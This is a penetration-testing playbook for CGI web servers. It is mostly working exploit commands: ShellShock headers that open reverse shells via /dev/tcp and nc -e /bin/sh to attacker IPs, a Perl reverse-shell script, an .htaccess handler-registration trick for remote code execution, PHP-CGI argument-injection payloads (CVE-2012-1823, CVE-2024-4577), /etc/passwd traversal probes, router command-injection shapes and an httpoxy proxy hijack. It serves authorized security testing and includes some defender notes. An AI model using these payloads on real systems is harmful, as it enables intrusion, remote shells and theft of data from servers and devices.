# CGI Pentesting — Field Playbook

## CGI fundamentals (orientation)

**When to use:** You see `*.cgi`, `cgi-bin/`, `cgi-sys/`, `*.pl`, `*.sh`, `*.py` reachable paths, or a server that identifies as `mod_cgi`/`cgi_mod`.

CGI is an interface, not a language. A server passes request metadata (as environment variables) and body data to an external program. The handler, the shebang, and file permissions decide what actually executes — a `.cgi` filename alone does not.

| Concept | Operational meaning |
|---|---|
| `SCRIPT_FILENAME` | Executable the server was told to run |
| `PATH_INFO` | Extra path data after the script name (RFC 3875) |
| `PATH_TRANSLATED` | Server-derived filesystem path, sometimes built from `PATH_INFO` |
| `HTTP_<HEADER>` | One env var per request header (`Host` → `HTTP_HOST`) |
| `QUERY_STRING` | Raw query string, no URL decoding done by the server |
| `REDIRECT_STATUS` | Set by server for internal redirects; checked by old PHP-CGI |

Preconditions for most tests: written authorization for the target host, an HTTP client, and a listener (netcat/ncat) on a reachable port for shell callbacks.

---

## Enumeration

**When to use:** First pass on any target with plausible CGI paths.

1. Probe classic locations and extensions:

```
curl -i http://target/cgi-bin/
curl -i http://target/cgi-sys/
curl -i http://target/index.cgi
curl -i http://target/test.pl
curl -i http://target/test.sh
curl -i http://target/test.py
```

2. Run Nikto against every CGI directory (`-C all`):

```
nikto -h http://target -C all
```

3. Wordlist the CGI namespace:

```
ffuf -u http://target/cgi-bin/FUZZ.cgi -w fcgi,fcgi.bak,pl,sh,py -mc all,200,301,302,403,500
gobuster dir -u http://target/cgi-bin/ -w /usr/share/seclists/Discovery/Web-Content/cgi-bin.txt -x cgi,pl,sh,py
```

4. Extract script names from HTML/JS: any `src=`, `action=`, or JS route referencing `/cgi-bin/...` is a candidate endpoint.

5. Record for each endpoint: auth required? method (GET/POST)? reflected parameters? response signature? Note any endpoint that behaves differently across `/cgi-bin/x.cgi` vs `/cgi-bin/x.cgi/anything`.

---

## Writing an executable into a CGI-enabled directory

**When to use:** An authorized upload path writes into a directory served by a CGI-enabled handler, and the server config actually executes CGI there.

Preconditions: upload allowed; target directory is `Options +ExecCGI` (or equivalent); `mod_cgi`/`mod_cgi_fcgi` enabled; Apache honors `AddHandler`/`AddType` in that scope; you can set the executable bit.

1. Upload a script with a `.cgi` (or any handler-registered extension) name.
2. Preserve the interpreter line — a Perl reverse shell must keep `#!/usr/bin/perl`.
3. Set executable permission:

```
chmod 0755 payload.cgi
```

4. Request it:

```
curl -i http://target/upload/path/payload.cgi
```

5. Judgment: the server configuration, not the filename, determines execution. A 403 or a plain download means CGI is not enabled for that directory — stop there.

A minimal Perl reverse shell skeleton (adapt from Kali's `webshells`):

```perl
#!/usr/bin/perl
use strict; use warnings;
use Socket;
my $host = "10.10.10.10"; my $port = 4242;
socket(my $s, AF_INET, SOCK_STREAM, 0) or die;
connect($s, sockaddr_in($port, inet_aton($host))) or die;
open(my $fh, "<&", $s); open(my $w, ">&", $s);
$fh->autoflush(1); $w->autoflush(1);
print $w "\n";
my $cmd = <$fh>;
print $w $cmd;
print $fh $cmd;
```

---

## Apache mod_cgi + .htaccess handler registration

**When to use:** Apache serves a writable directory, `mod_cgi` is loaded, and PHP `disable_functions` blocks your direct calls — you can register a new CGI extension and run a file outside the PHP interpreter.

Preconditions: `mod_cgi` enabled; Apache config grants `AllowOverride` (FileInfo/Options) or you control the main server config; you can write `.htaccess` and the script file into the same web-accessible directory; `Options +ExecCGI` for that directory.

1. Confirm `mod_cgi` presence and that the directory is writable:

```
curl -sI http://target/ | grep -i server
curl -i -X PUT --data-binary @payload.sh http://target/uploads/payload.sh
```

2. Write `.htaccess` registering the extension as a CGI handler:

```
AddHandler cgi-script .sh
```

3. Write the payload with a shebang and make it executable:

```bash
#!/bin/bash
echo "Content-Type: text/plain"
echo
id
uname -a
```

```
chmod 0755 payload.sh
```

4. Request it:

```
curl -i http://target/uploads/payload.sh
```

5. Signals: shell output rendered as `text/plain` (handler ran it), 500 with shebang error (ran but interpreter missing), 403 (no `ExecCGI`), raw source download (handler not registered).

6. Cleanup: delete `.htaccess` and payload after testing.

Detection/hardening notes for the report: any `AddHandler`/`AddType` directive introduced by an unprivileged write path is a handler-registration RCE; `AllowOverride` should be minimal, `ExecCGI` restricted to dedicated directories.

---

## ShellShock (CVE-2014-6271 family)

**When to use:** CGI script backed by an old/patched-but-vulnerable Bash, old Apache with `cgi_mod`/`cgi-bin` folder, or Nikto flagged it.

Preconditions: the CGI program is a shell script whose interpreter is Bash (check the shebang) or a wrapper that passes headers into the environment; the host is vulnerable Bash (fixed in 5.0 patch 31-era distro updates; verify with the OS package version).

1. Enumerate all CGI pages, then test each with a harmless echo.
2. Nmap script (scans a specific URI):

```
nmap 10.2.1.31 -p 80 --script=http-shellshock --script-args uri=/cgi-bin/admin.cgi
```

3. Reflected test (string must appear in the body):

```
curl -H 'User-Agent: () { :; }; echo "VULNERABLE TO SHELLSHOCK"' http://10.1.2.32/cgi-bin/admin.cgi 2>/dev/null | grep 'VULNERABLE'
```

4. Blind test (measure delay):

```
curl -H 'User-Agent: () { :; }; /bin/bash -c "sleep 5"' http://10.11.2.12/cgi-bin/admin.cgi
```

5. Out-of-band test — header choice matters (`Proxy`, `Referer`, `Cookie` are also mapped to env vars):

```
curl -H 'Cookie: () { :;}; /bin/bash -i >& /dev/tcp/10.10.10.10/4242 0>&1' http://10.10.10.10/cgi-bin/user.sh
```

6. Raw HTTP payload variants:

```
echo -e "HEAD /cgi-bin/status HTTP/1.1\r\nUser-Agent: () { :;}; /usr/bin/nc -l -p 9999 -e /bin/sh\r\nHost: vulnerable\r\nConnection: close\r\n\r\n" | nc vulnerable 8
echo -e "HEAD /cgi-bin/status HTTP/1.1\r\nUser-Agent: () { :;}; /usr/bin/nc 192.168.159.1 443 -e /bin/sh\r\nHost: vulnerable\r\nConnection: close\r\n\r\n" | nc vulnerable 80
curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/10.11.0.41/80 0>&1' http://10.1.2.11/cgi-bin/admin.cgi
```

7. Metasploit module:

```
use multi/http/apache_mod_cgi_bash_env_exec
set targeturi /cgi-bin/admin.cgi
set rhosts 10.1.2.11
run
```

8. Auxiliary tooling:

```
python shellshocker.py http://10.11.1.71/cgi-bin/admin.cgi
```

Note: a 500 error page often means the injected command ran and failed, not that the target is immune — confirm with blind/OOB timing.

---

## PATH_INFO / PATH_TRANSLATED abuse

**When to use:** A CGI endpoint accepts extra path data after the script name instead of rejecting it.

Preconditions: server maps the CGI path to a script (Apache `ScriptAlias`/`Alias` + `mod_cgi`, or `AcceptPathInfo On`).

1. Baseline the endpoint:

```
curl -i http://target/cgi-bin/app.cgi
```

2. Probe extra path variants:

```
curl -i http://target/cgi-bin/app.cgi/test
curl -i http://target/cgi-bin/app.cgi/%2e%2e/%2e%2e/etc/passwd
curl -i http://target/cgi-bin/app.cgi/.//admin
curl -i http://target/cgi-bin/app.cgi/;id
curl -i http://target/cgi-bin/app.cgi//x
curl -i http://target/cgi-bin/app.cgi/%2fetc%2fpasswd
```

3. What to look for:

| Signal | Interpretation |
|---|---|
| Different content or auth decision with extra path | App silently accepts PATH_INFO and branches on it |
| Error leaking a translated filesystem path | Server exposes `PATH_TRANSLATED` / script directory |
| Templates/language files/firmware objects selected by path | Dispatcher maps PATH_INFO to internal resources |
| Command output reflected | PATH_INFO concatenated into a shell command |

4. If a script that should not tolerate extra path still serves it, keep fuzzing encoded separators, duplicate slashes, and dot segments — that tolerance is the vulnerability's entry point.

---

## Centralized CGI dispatchers (selector-parameter routers)

**When to use:** One CGI endpoint multiplexes many privileged actions via a selector parameter (e.g. `topicurl=<handler>` on `/cgi-bin/cstecgi.cgi`), typical of embedded device web UIs.

1. Map the selector and handlers:
   - Scrape HTML/JS for handler names and parameter shapes.
   - Brute-force with a wordlist.
   - Unpack firmware and grep the dispatcher source for handler strings.
2. Test unauthenticated reachability per handler — some skip the auth check.
3. Prioritize handlers that call system utilities or touch files.
4. Exploit shapes:

```
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Content-Type: application/x-www-form-urlencoded

# 1) Option/flag injection (no shell metacharacters): flip argv of downstream tools
topicurl= &param=-n

# 2) Parameter-to-shell injection (classic RCE) when a handler concatenates into a shell
topicurl=setEasyMeshAgentCfg&agentName=;id;

# 3) Validator bypass -> arbitrary file write in file-touching handlers
topicurl=setWizardCfg& =/etc/init.d/S99rc
```

5. Validation notes: weak validators often filter a character list but miss a **leading hyphen** — test parameters beginning with `-` for argv injection, and test omitted/empty values where a filter expects a prefix.

6. Report language for defenders: enforce auth on every state-changing handler, allowlist handler names and parameter types/lengths, never pass user-controlled strings as command-line flags, never build shell command strings by concatenation.

---

## PHP-CGI argument injection (old PHP: CVE-2012-1823 / CVE-2012-2311)

**When to use:** Target runs PHP under CGI and the version is old (PHP < 5.3.12 or < 5.4.2). PHP-CGI is invoked without a normal query parameter, especially without `=`.

1. Test for source disclosure (`-s`):

```
curl -i "http://target/index.php?-s"
```

2. Get code execution (`-d` overrides + `php://input` as prepend file):

```
curl -i --data-binary "<?php system(\$_GET['c']); ?>" "http://target/?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input&c=id"
```

3. Verify against the host's PHP build (`php -v`, `Server: X-Powered-By`); patched builds reject the request with the PHP security alert page.

---

## PHP-CGI argument injection on Windows (CVE-2024-4577)

**When to use:** Windows host with PHP reachable via CGI (XAMPP and similar), particularly one that already blocks the classic `-d` trick.

Preconditions: Windows-only (Best-Fit character conversion); PHP version in the affected range; the `php-cgi` binary used, not php-fpm/mod_php.

1. Send the soft-hyphen variant (`%AD` → `-` before PHP parses arguments):

```
curl -i -X POST \
--data "<?php echo 'RCE'; ?>" \
"http://target/test.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input"
```

2. Confirmation: response renders your PHP output (or `phpinfo()`), not the PHP security alert page.
3. Reachable payloads in the same body slot: any PHP code — the body is prepended and executed.

Notes for the report:

| Item | Detail |
|---|---|
| Trigger bytes | `%AD` (0xAD) soft hyphen, attacker-controlled |
| Original repro code pages | 932, 936, 950; other locales need assessment (web-server × code-page combos differ) |
| First fix versions | 8.1.29, 8.2.20, 8.3.8 — **incomplete** |
| Complete fix baselines | 8.1.30, 8.2.24, 8.3.12 (later parameter-injection bypass) |
| Remediation | Fully updated, still-supported PHP branch — not the first fixed build |

---

## PHP-CGI post-fix quote smuggling (rare Windows code pages)

**When to use:** An appliance looks patched (post-8.1.30/8.2.24/8.3.12) yet still behaves vulnerably; the host's Windows ANSI code page was manually pointed at an OEM code page.

Preconditions: Windows registry change pointing ACP at an OEM code page (e.g. 437); code page turns `%A8` into `"`; Windows command-line parsing then strips the generated quote pair around `-s`, restoring the option.

1. Source-disclosure canary:

```
curl -i 'http://target/index.php?%A8-s%A8'
```

2. Interpretation: source output instead of the security alert page means the option survived; verify on the actual code-page configuration before escalating, and report the registry misconfiguration alongside the software version.

---

## cgi.force_redirect environment collision

**When to use:** Older PHP-CGI deployments; you suspect `cgi.force_redirect` is being bypassed, potentially chaining into file inclusion when `SCRIPT_FILENAME` is attacker-influenced.

Mechanism: PHP-CGI accepted either `REDIRECT_STATUS` or `HTTP_REDIRECT_STATUS` as proof of a server-side redirect; CGI turns a client-supplied `Redirect-Status` header into `HTTP_REDIRECT_STATUS`, so a direct request can satisfy the check.

1. Compare direct call with and without the colliding header:

```
curl -i 'http://target/cgi-bin/php/secretdir/script.php'
curl -i -H 'Redirect-Status: 1' \
'http://target/cgi-bin/php/secretdir/script.php'
```

2. Signal: response changes from PHP's "Security Alert!" page to normal script handling.
3. Before claiming file inclusion, verify the handler mapping and how `SCRIPT_FILENAME` is constructed — the header collision alone is not RCE.
4. Fixed in 8.1.30, 8.2.24, 8.3.12.

---

## httpoxy (Proxy / HTTP_PROXY)

**When to use:** The CGI application performs server-side HTTP requests during your session — update checks, webhooks, API calls, avatar fetches, SSO helpers.

Mechanism: CGI maps each request header to an env var, so `Proxy: http://attacker:8080` becomes `HTTP_PROXY`, which many HTTP client libraries trust as the upstream proxy.

1. Send the header:

```
curl -H 'Proxy: http://ATTACKER:8080' http://target/cgi-bin/report.cgi
```

2. Run a listener on your side and watch for the victim's outbound request:

```
nc -lvp 8080
```

3. Impact if trusted: you proxy the victim's outbound traffic, capture internal HTTP traffic with credentials/tokens, or redirect internal subrequests to attacker-chosen destinations.
4. Historical scope: CGI-style PHP, Python CGI handlers, and Go `net/http/cgi` deployments.
5. Defender note: unsetting `$_SERVER['HTTP_PROXY']` is often insufficient — code and libraries may read `getenv('HTTP_PROXY')`; strip the `Proxy` header at the proxy/web-server layer instead.

---

## Coverage checklist

| Technique | Precondition | Pass/fail artifact |
|---|---|---|
| CGI discovery | HTTP reachable | Endpoint list with auth status |
| Upload execution | Write access + `ExecCGI` | Callback shell or error type |
| mod_cgi handler registration | `AllowOverride` + writable dir + `mod_cgi` | `.htaccess` + shell output |
| ShellShock | Bash-backed CGI, vulnerable Bash | Reflected string / delay / OOB callback |
| PATH_INFO abuse | Script tolerates extra path | Path-derived content or leak |
| Centralized dispatcher | Selector parameter identified | Unauthenticated handler or injected argv/command |
| PHP-CGI old | PHP < 5.3.12 / < 5.4.2 | `?-s` source disclosure |
| PHP-CGI Windows | Windows + PHP-CGI | `%ADd` payload executed |
| Quote smuggling | ACP set to OEM code page | `%A8-s%A8` source output |
| force_redirect collision | Older PHP-CGI | Behavior change with `Redirect-Status` header |
| httpoxy | App makes server-side HTTP calls | Victim request arriving at your listener |
